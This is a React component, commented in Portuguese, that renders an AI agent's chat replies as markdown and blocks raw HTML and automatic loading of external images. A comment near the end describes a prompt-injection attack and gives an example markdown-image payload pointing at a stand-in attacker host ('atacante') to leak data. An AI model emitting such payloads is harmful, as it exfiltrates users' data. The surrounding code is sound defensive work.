import ReactMarkdown, { type Components } from 'react-markdown'
import remarkGfm from 'remark-gfm'

// Mapeia cada elemento do markdown para classes do Tailwind no padrão do chat.
// HTML cru vindo do agente não é renderizado (comportamento padrão do react-markdown).
const components: Components = {
  p: ({ node: _node, ...props }) => <p className="m-0" {...props} />,
  h1: ({ node: _node, ...props }) => <h3 className="m-0 text-lg font-bold text-heading" {...props} />,
  h2: ({ node: _node, ...props }) => <h4 className="m-0 text-base font-bold text-heading" {...props} />,
  h3: ({ node: _node, ...props }) => <h5 className="m-0 text-sm font-bold text-heading" {...props} />,
  h4: ({ node: _node, ...props }) => <h6 className="m-0 text-sm font-semibold text-heading" {...props} />,
  strong: ({ node: _node, ...props }) => <strong className="font-semibold text-heading" {...props} />,
  ul: ({ node: _node, ...props }) => <ul className="m-0 list-disc space-y-1 ps-5" {...props} />,
  ol: ({ node: _node, ...props }) => <ol className="m-0 list-decimal space-y-1 ps-5" {...props} />,
  li: ({ node: _node, ...props }) => <li className="ps-0.5" {...props} />,
  a: ({ node: _node, ...props }) => (
    <a
      className="font-medium text-[#bed084] underline underline-offset-2 hover:text-[#a9bd6c]"
      target="_blank"
      rel="noopener noreferrer"
      {...props}
    />
  ),
  blockquote: ({ node: _node, ...props }) => (
    <blockquote className="m-0 border-s-4 border-default-strong ps-3 text-body italic" {...props} />
  ),
  hr: () => <hr className="my-1 border-default-strong" />,
  code: ({ node: _node, className, ...props }) => (
    <code
      className={`${className ?? ''} rounded bg-neutral-primary-soft px-1 py-0.5 font-mono text-[0.85em] text-heading`}
      {...props}
    />
  ),
  pre: ({ node: _node, ...props }) => (
    <pre
      className="m-0 overflow-x-auto rounded-base bg-neutral-primary-soft p-3 text-xs [&>code]:bg-transparent [&>code]:p-0"
      {...props}
    />
  ),
  table: ({ node: _node, ...props }) => (
    <div className="overflow-x-auto">
      <table className="w-full border-collapse text-start text-xs" {...props} />
    </div>
  ),
  th: ({ node: _node, ...props }) => (
    <th className="border border-default-strong px-2 py-1 text-start font-semibold text-heading" {...props} />
  ),
  td: ({ node: _node, ...props }) => <td className="border border-default-strong px-2 py-1 align-top" {...props} />,
  // Imagens externas não são carregadas automaticamente: uma resposta manipulada (prompt injection)
  // poderia usar ![](https://atacante/?d=...) para vazar dados só de exibir a mensagem.
  // Em vez da imagem, mostra um link que só abre se o usuário clicar.
  img: ({ src, alt }) =>
    typeof src === 'string' && /^https?:\/\//i.test(src) ? (
      <a
        href={src}
        target="_blank"
        rel="noopener noreferrer"
        className="font-medium text-[#bed084] underline underline-offset-2 hover:text-[#a9bd6c]"
      >
        {alt || 'Ver imagem'}
      </a>
    ) : (
      <span>{alt}</span>
    ),
}

export default function MarkdownMessage({ content }: { content: string }) {
  return (
    <div className="flex flex-col gap-2 whitespace-normal">
      <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
        {content}
      </ReactMarkdown>
    </div>
  )
}
